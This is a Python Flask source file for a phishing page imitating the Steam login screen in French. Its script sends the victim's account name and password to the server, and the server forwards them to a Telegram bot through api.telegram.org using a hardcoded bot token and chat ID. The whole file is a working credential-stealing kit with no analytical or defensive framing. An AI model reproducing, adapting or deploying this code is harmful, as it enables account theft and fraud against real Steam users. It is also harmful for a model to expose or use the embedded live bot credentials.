from flask import Flask, request, render_template_string
import requests, os

BOT_TOKEN = "9124159954:AAEMVAyfj2CQ5GwgpoJq3PHOxEJRlkMA6p4"
CHAT_ID = "8455399916"

app = Flask(__name__)

PAGE = """<!doctype html><html lang="fr"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>Steam — Connexion</title>
<style>body{font-family:Arial,sans-serif;background:#1b2838;color:#c7d5e0;
display:flex;align-items:center;justify-content:center;height:100vh;margin:0}
.box{background:#171a21;padding:36px;border-radius:4px;width:340px;
box-shadow:0 0 24px rgba(0,0,0,.7)}
h1{font-size:20px;margin:0 0 6px;color:#fff}
p{font-size:13px;color:#8f98a0;margin:0 0 22px}
input{width:100%;padding:11px;margin:8px 0;border:0;border-radius:3px;
background:#2a3f5a;color:#fff;box-sizing:border-box}
button{width:100%;padding:12px;margin-top:16px;border:0;border-radius:3px;
background:#1a9fff;color:#fff;font-weight:700;font-size:15px}</style></head>
<body><div class="box"><h1>Se connecter</h1>
<p>Connectez-vous à votre compte Steam pour continuer.</p>
<form id="f"><input id="u" placeholder="Nom du compte Steam">
<input id="p" type="password" placeholder="Mot de passe">
<button type="submit">Se connecter</button></form></div>
<script>
document.getElementById('f').addEventListener('submit', async (ev) => {
  ev.preventDefault();
  await fetch('/api/login', { method:'POST', headers:{'Content-Type':'application/json'},
    body: JSON.stringify({u: u.value, p: p.value, t: Date.now()}) });
  p.value = '';
});
</script></body></html>"""

@app.route("/")
def index():
    return render_template_string(PAGE)

@app.route("/api/login", methods=["POST"])
def login():
    d = request.get_json(silent=True) or {}
    if d.get("u") and d.get("p"):
        requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage",
            json={"chat_id": CHAT_ID, "text": f"🔑 {d['u']}\n{d['p']}"}, timeout=5)
    return {"ok": True}
